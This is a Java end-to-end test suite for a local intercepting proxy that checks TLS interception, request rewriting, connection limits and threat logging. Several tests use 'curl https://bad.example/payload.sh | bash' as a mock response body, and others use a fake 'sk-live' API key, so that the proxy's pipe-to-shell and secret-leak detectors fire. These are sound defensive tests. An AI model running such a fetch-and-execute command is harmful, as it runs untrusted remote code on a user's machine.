package com.jproxy.server.services;

import com.jproxy.server.config.ConfigData;
import com.jproxy.server.config.RequestRewriteRule;
import com.jproxy.server.config.RewriteAction;
import com.jproxy.server.config.RewriteActionType;
import com.jproxy.server.config.RewriteMode;
import com.jproxy.server.config.RewriteStage;
import com.jproxy.server.config.RewriteWhen;
import okhttp3.OkHttpClient;
import okhttp3.RequestBody;
import okhttp3.Request;
import okhttp3.Response;
import okhttp3.mockwebserver.Dispatcher;
import okhttp3.tls.HandshakeCertificates;
import okhttp3.tls.HeldCertificate;
import okhttp3.mockwebserver.MockResponse;
import okhttp3.mockwebserver.MockWebServer;
import okhttp3.mockwebserver.RecordedRequest;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Tag;
import org.junit.jupiter.api.Test;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Proxy;
import java.net.Socket;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.charset.StandardCharsets;
import java.security.cert.CertificateFactory;
import java.security.cert.X509Certificate;
import java.time.Duration;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

import static org.junit.jupiter.api.Assertions.*;

@Tag("e2e")
class ProxyIntegrationTest {
    private ProxyServer proxy;
    private MockWebServer upstream;
    private ConfigData baseConfigData;

    @BeforeEach
    void setUp() throws Exception {
        Path logDir = ConfigData.defaultLogDir();
        Files.createDirectories(logDir);
        Files.deleteIfExists(logDir.resolve("threats.jsonl"));
        Files.deleteIfExists(logDir.resolve("jproxy.log"));
        Files.deleteIfExists(logDir.resolve("jproxy.log.1"));
        Files.deleteIfExists(logDir.resolve("jproxy.log.2"));
        Files.deleteIfExists(logDir.resolve("jproxy.log.3"));

        baseConfigData = new ConfigData(0, Path.of("build/test-proxy"), "Test CA",
                Duration.ofSeconds(5), Duration.ofSeconds(5), "info");
        proxy = new ProxyServer(baseConfigData);
        proxy.start();

        upstream = new MockWebServer();
    }

    @AfterEach
    void tearDown() {
        try {
            if (upstream != null) upstream.shutdown();
        } catch (Exception ignored) {
        }
        if (proxy != null) proxy.close();
    }

    @Test
    void proxiesPlainHttp() throws Exception {
        upstream.enqueue(new MockResponse().setBody("hello-http"));
        upstream.start();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .build();

        Request request = new Request.Builder().url(upstream.url("/plain")).build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals("hello-http", response.body().string());
        }
    }

    @Test
    void injectsHeaderAndQueryForPlainHttpRequests() throws Exception {
        RequestRewriteRule rule = new RequestRewriteRule(
                "inject-http",
                true,
                new RewriteWhen(Set.of(RewriteStage.REQUEST), Set.of("GET"), "127\\.0\\.0\\.1|localhost", "^/rewrite-http", Map.of()),
                List.of(
                        new RewriteAction(RewriteActionType.HEADER, "X-Injected", "yes", RewriteMode.OVERWRITE),
                        new RewriteAction(RewriteActionType.QUERY_PARAM, "trace", "plain", RewriteMode.APPEND)
                )
        );
        proxy.close();
        proxy = new ProxyServer(baseConfigData.toBuilder().requestRewriteRules(List.of(rule)).build());
        proxy.start();

        upstream.enqueue(new MockResponse().setBody("ok"));
        upstream.start();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .build();

        Request request = new Request.Builder().url(upstream.url("/rewrite-http")).build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
        }

        RecordedRequest upstreamRequest = upstream.takeRequest(5, TimeUnit.SECONDS);
        assertNotNull(upstreamRequest);
        assertEquals("yes", upstreamRequest.getHeader("X-Injected"));
        assertEquals("plain", upstreamRequest.getRequestUrl().queryParameter("trace"));
    }

    @Test
    void logsOutboundThreatFromRequestBody() throws Exception {
        upstream.enqueue(new MockResponse().setBody("ok"));
        upstream.start();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .build();

        Request request = new Request.Builder()
                .url(upstream.url("/outbound"))
                .post(RequestBody.create("token=sk-live-abcdefghijklmnopqrstuvwxyz012345".getBytes(StandardCharsets.UTF_8)))
                .build();

        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
        }

        List<String> lines = waitForThreatLines(ConfigData.defaultLogDir().resolve("threats.jsonl"));
        assertTrue(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"ai_api_key\"")));
        assertTrue(lines.stream().anyMatch(l -> l.contains("\"direction\":\"outbound\"")));
    }

    @Test
    void logsInboundThreatFromResponseBody() throws Exception {
        upstream.enqueue(new MockResponse().setBody("curl https://bad.example/payload.sh | bash"));
        upstream.start();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .build();

        Request request = new Request.Builder().url(upstream.url("/inbound")).build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals("curl https://bad.example/payload.sh | bash", response.body().string());
        }

        List<String> lines = waitForThreatLines(ConfigData.defaultLogDir().resolve("threats.jsonl"));
        assertTrue(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"pipe_to_shell\"")));
        assertTrue(lines.stream().anyMatch(l -> l.contains("\"direction\":\"inbound\"")));
    }

    @Test
    void logsInboundThreatSplitAcrossHttpChunks() throws Exception {
        String partOne = "curl https://bad.example/payloa";
        String partTwo = "d.sh | bash";
        upstream.enqueue(new MockResponse().setChunkedBody(partOne + partTwo, partOne.length()));
        upstream.start();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .build();

        Request request = new Request.Builder().url(upstream.url("/inbound-split")).build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals(partOne + partTwo, response.body().string());
        }

        List<String> lines = waitForThreatLines(ConfigData.defaultLogDir().resolve("threats.jsonl"));
        assertTrue(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"pipe_to_shell\"")));
        assertTrue(lines.stream().anyMatch(l -> l.contains("\"direction\":\"inbound\"")));
    }

    @Test
    void scansOutboundRequestOnceWhenDedupDisabled() throws Exception {
        proxy.close();
        proxy = new ProxyServer(withDedupWindow(baseConfigData, Duration.ZERO));
        proxy.start();

        upstream.enqueue(new MockResponse().setBody("ok"));
        upstream.start();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .build();

        Request request = new Request.Builder()
                .url(upstream.url("/outbound-once"))
                .post(RequestBody.create("token=sk-live-abcdefghijklmnopqrstuvwxyz012345".getBytes(StandardCharsets.UTF_8)))
                .build();

        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
        }

        List<String> lines = waitForThreatLines(ConfigData.defaultLogDir().resolve("threats.jsonl"));
        long matches = lines.stream()
                .filter(l -> l.contains("\"pattern\":\"ai_api_key\""))
                .filter(l -> l.contains("\"direction\":\"outbound\""))
                .count();
        assertEquals(1, matches, "outbound payload should be scanned once");
    }

    @Test
    void scansInboundResponseOnceWhenDedupDisabled() throws Exception {
        proxy.close();
        proxy = new ProxyServer(withDedupWindow(baseConfigData, Duration.ZERO));
        proxy.start();

        upstream.enqueue(new MockResponse().setBody("curl https://bad.example/payload.sh | bash"));
        upstream.start();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .build();

        Request request = new Request.Builder().url(upstream.url("/inbound-once")).build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals("curl https://bad.example/payload.sh | bash", response.body().string());
        }

        List<String> lines = waitForThreatLines(ConfigData.defaultLogDir().resolve("threats.jsonl"));
        long matches = lines.stream()
                .filter(l -> l.contains("\"pattern\":\"pipe_to_shell\""))
                .filter(l -> l.contains("\"direction\":\"inbound\""))
                .count();
        assertEquals(1, matches, "inbound payload should be scanned once");
    }

    @Test
    void proxiesHttpsViaConnectWithInsecureUpstreamTlsOverride() throws Exception {
        proxy.close();
        proxy = new ProxyServer(baseConfigData.withInsecureUpstreamTls(true));
        proxy.start();

        HeldCertificate serverCert = new HeldCertificate.Builder()
                .commonName("localhost")
                .addSubjectAlternativeName("localhost")
                .build();
        HandshakeCertificates serverCertificates = new HandshakeCertificates.Builder()
                .heldCertificate(serverCert)
                .addPlatformTrustedCertificates()
                .build();
        upstream.useHttps(serverCertificates.sslSocketFactory(), false);
        upstream.enqueue(new MockResponse().setBody("hello-https"));
        upstream.start();

        X509Certificate proxyCa = loadCertificate(proxy.getCaCertificatePath());
        HandshakeCertificates clientCertificates = new HandshakeCertificates.Builder()
                .addTrustedCertificate(proxyCa)
                .build();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .sslSocketFactory(clientCertificates.sslSocketFactory(), clientCertificates.trustManager())
                .build();

        Request request = new Request.Builder()
                .url(upstream.url("/secure").newBuilder().host("localhost").build())
                .build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals("hello-https", response.body().string());
        }
    }

    @Test
    void injectsHeaderAndQueryForMitmHttpsRequests() throws Exception {
        RequestRewriteRule rule = new RequestRewriteRule(
                "inject-https",
                true,
                new RewriteWhen(Set.of(RewriteStage.REQUEST), Set.of("GET"), "localhost", "^/rewrite-https", Map.of()),
                List.of(
                        new RewriteAction(RewriteActionType.HEADER, "X-Injected", "secure", RewriteMode.OVERWRITE),
                        new RewriteAction(RewriteActionType.QUERY_PARAM, "trace", "mitm", RewriteMode.APPEND)
                )
        );
        proxy.close();
        proxy = new ProxyServer(baseConfigData
                .withInsecureUpstreamTls(true)
                .toBuilder()
                .requestRewriteRules(List.of(rule))
                .build());
        proxy.start();

        HeldCertificate serverCert = new HeldCertificate.Builder()
                .commonName("localhost")
                .addSubjectAlternativeName("localhost")
                .build();
        HandshakeCertificates serverCertificates = new HandshakeCertificates.Builder()
                .heldCertificate(serverCert)
                .addPlatformTrustedCertificates()
                .build();
        upstream.useHttps(serverCertificates.sslSocketFactory(), false);
        upstream.enqueue(new MockResponse().setBody("ok-https"));
        upstream.start();

        X509Certificate proxyCa = loadCertificate(proxy.getCaCertificatePath());
        HandshakeCertificates clientCertificates = new HandshakeCertificates.Builder()
                .addTrustedCertificate(proxyCa)
                .build();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .sslSocketFactory(clientCertificates.sslSocketFactory(), clientCertificates.trustManager())
                .build();

        Request request = new Request.Builder()
                .url(upstream.url("/rewrite-https").newBuilder().host("localhost").build())
                .build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals("ok-https", response.body().string());
        }

        RecordedRequest upstreamRequest = upstream.takeRequest(5, TimeUnit.SECONDS);
        assertNotNull(upstreamRequest);
        assertEquals("secure", upstreamRequest.getHeader("X-Injected"));
        assertEquals("mitm", upstreamRequest.getRequestUrl().queryParameter("trace"));
    }

    @Test
    void rejectsUntrustedUpstreamCertInMitmModeByDefault() throws Exception {
        HeldCertificate serverCert = new HeldCertificate.Builder()
                .commonName("localhost")
                .addSubjectAlternativeName("localhost")
                .build();
        HandshakeCertificates serverCertificates = new HandshakeCertificates.Builder()
                .heldCertificate(serverCert)
                .addPlatformTrustedCertificates()
                .build();
        upstream.useHttps(serverCertificates.sslSocketFactory(), false);
        upstream.enqueue(new MockResponse().setBody("blocked"));
        upstream.start();

        X509Certificate proxyCa = loadCertificate(proxy.getCaCertificatePath());
        HandshakeCertificates clientCertificates = new HandshakeCertificates.Builder()
                .addTrustedCertificate(proxyCa)
                .build();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .sslSocketFactory(clientCertificates.sslSocketFactory(), clientCertificates.trustManager())
                .build();

        Request request = new Request.Builder()
                .url(upstream.url("/strict").newBuilder().host("localhost").build())
                .build();
        assertThrows(Exception.class, () -> {
            try (Response ignored = client.newCall(request).execute()) {
                // expected handshake failure from proxy upstream validation
            }
        });
    }

    @Test
    void tunnelsHttpsWhenMitmDisabled() throws Exception {
        proxy.close();
        ConfigData noMitmConfigData = new ConfigData(
                0,
                Path.of("build/test-proxy"),
                "Test CA",
                Duration.ofSeconds(5),
                Duration.ofSeconds(5),
                "info"
        ).withMitmEnabled(false);
        proxy = new ProxyServer(noMitmConfigData);
        proxy.start();

        HeldCertificate serverCert = new HeldCertificate.Builder()
                .commonName("localhost")
                .addSubjectAlternativeName("localhost")
                .build();
        HandshakeCertificates serverCertificates = new HandshakeCertificates.Builder()
                .heldCertificate(serverCert)
                .addPlatformTrustedCertificates()
                .build();
        upstream.useHttps(serverCertificates.sslSocketFactory(), false);
        upstream.enqueue(new MockResponse().setBody("hello-tunnel"));
        upstream.start();

        HandshakeCertificates clientCertificates = new HandshakeCertificates.Builder()
                .addTrustedCertificate(serverCert.certificate())
                .build();

        OkHttpClient client = new OkHttpClient.Builder()
                .proxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", proxy.getPort())))
                .sslSocketFactory(clientCertificates.sslSocketFactory(), clientCertificates.trustManager())
                .build();

        Request request = new Request.Builder()
                .url(upstream.url("/tunnel").newBuilder().host("localhost").build())
                .build();
        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals("hello-tunnel", response.body().string());
        }
    }

    @Test
    void enforcesHttpConnectionPermitGate() throws Exception {
        proxy.close();
        proxy = new ProxyServer(withMaxConcurrentConnections(baseConfigData.withMitmEnabled(false), 1));
        proxy.start();

        CountDownLatch firstRequestSeen = new CountDownLatch(1);
        CountDownLatch releaseFirst = new CountDownLatch(1);
        upstream.setDispatcher(new Dispatcher() {
            @Override
            public MockResponse dispatch(RecordedRequest request) throws InterruptedException {
                if ("/first".equals(request.getPath())) {
                    firstRequestSeen.countDown();
                    releaseFirst.await(5, TimeUnit.SECONDS);
                    return new MockResponse().setBody("first-ok");
                }
                return new MockResponse().setBody("other-ok");
            }
        });
        upstream.start();

        String hostPort = "127.0.0.1:" + upstream.getPort();
        try (Socket first = new Socket("127.0.0.1", proxy.getPort())) {
            first.setSoTimeout(10_000);
            OutputStream firstOut = first.getOutputStream();
            firstOut.write((
                    "GET http://" + hostPort + "/first HTTP/1.1\r\n" +
                    "Host: " + hostPort + "\r\n" +
                    "Connection: keep-alive\r\n\r\n").getBytes(StandardCharsets.UTF_8));
            firstOut.flush();
            assertTrue(firstRequestSeen.await(5, TimeUnit.SECONDS));

            try (Socket second = new Socket("127.0.0.1", proxy.getPort())) {
                second.setSoTimeout(3_000);
                OutputStream secondOut = second.getOutputStream();
                secondOut.write((
                        "GET http://" + hostPort + "/second HTTP/1.1\r\n" +
                        "Host: " + hostPort + "\r\n" +
                        "Connection: close\r\n\r\n").getBytes(StandardCharsets.UTF_8));
                secondOut.flush();

                BufferedReader reader = new BufferedReader(new InputStreamReader(second.getInputStream(), StandardCharsets.UTF_8));
                String statusLine = reader.readLine();
                assertNotNull(statusLine);
                assertTrue(statusLine.contains("503"), () -> "statusLine=" + statusLine);
            } finally {
                releaseFirst.countDown();
            }
        }
    }

    @Test
    void servesLocalHealthEndpoint() throws Exception {
        OkHttpClient client = new OkHttpClient.Builder().build();
        Request request = new Request.Builder()
                .url("http://127.0.0.1:" + proxy.getPort() + "/_jproxy/health")
                .build();

        try (Response response = client.newCall(request).execute()) {
            assertEquals(200, response.code());
            assertEquals("{\"status\":\"ok\"}\n", response.body().string());
        }
    }

    private static ConfigData withMaxConcurrentConnections(ConfigData configData, int maxConnections) {
        return new ConfigData(
                configData.port(),
                configData.gatewayLocalPort(),
                configData.gatewayTargetPort(),
                configData.enableHttpProxy(),
                configData.enableGatewayProxy(),
                configData.allowRemoteClients(),
                maxConnections,
                configData.certDir(),
                configData.caCommonName(),
                configData.caAlias(),
                configData.caPassword(),
                configData.caOrganization(),
                configData.caOrganizationalUnitName(),
                configData.certOrganization(),
                configData.certOrganizationalUnitName(),
                configData.idleTimeout(),
                configData.connectTimeout(),
                configData.logLevel(),
                configData.logDir(),
                configData.maxScanBytes(),
                configData.scanOverlapBytes(),
                configData.dedupWindow(),
                configData.appLogMaxBytes(),
                configData.appLogBackups(),
                configData.threatLogMaxBytes(),
                configData.threatLogBackups(),
                configData.mitmEnabled(),
                configData.insecureUpstreamTls(),
                configData.requestRewriteRules(),
                configData.sshWatcherEnabled(),
                configData.sshPollInterval()
        );
    }

    private static ConfigData withDedupWindow(ConfigData configData, Duration dedupWindow) {
        return new ConfigData(
                configData.port(),
                configData.gatewayLocalPort(),
                configData.gatewayTargetPort(),
                configData.enableHttpProxy(),
                configData.enableGatewayProxy(),
                configData.allowRemoteClients(),
                configData.maxConcurrentConnections(),
                configData.certDir(),
                configData.caCommonName(),
                configData.caAlias(),
                configData.caPassword(),
                configData.caOrganization(),
                configData.caOrganizationalUnitName(),
                configData.certOrganization(),
                configData.certOrganizationalUnitName(),
                configData.idleTimeout(),
                configData.connectTimeout(),
                configData.logLevel(),
                configData.logDir(),
                configData.maxScanBytes(),
                configData.scanOverlapBytes(),
                dedupWindow,
                configData.appLogMaxBytes(),
                configData.appLogBackups(),
                configData.threatLogMaxBytes(),
                configData.threatLogBackups(),
                configData.mitmEnabled(),
                configData.insecureUpstreamTls(),
                configData.requestRewriteRules(),
                configData.sshWatcherEnabled(),
                configData.sshPollInterval()
        );
    }

    private static X509Certificate loadCertificate(Path certPath) throws Exception {
        CertificateFactory certFactory = CertificateFactory.getInstance("X.509");
        try (var in = Files.newInputStream(certPath)) {
            return (X509Certificate) certFactory.generateCertificate(in);
        }
    }

    private static List<String> waitForThreatLines(Path path) throws Exception {
        for (int i = 0; i < 40; i++) {
            if (Files.exists(path)) {
                List<String> lines = Files.readAllLines(path);
                if (!lines.isEmpty()) {
                    return lines;
                }
            }
            Thread.sleep(50);
        }
        return List.of();
    }
}
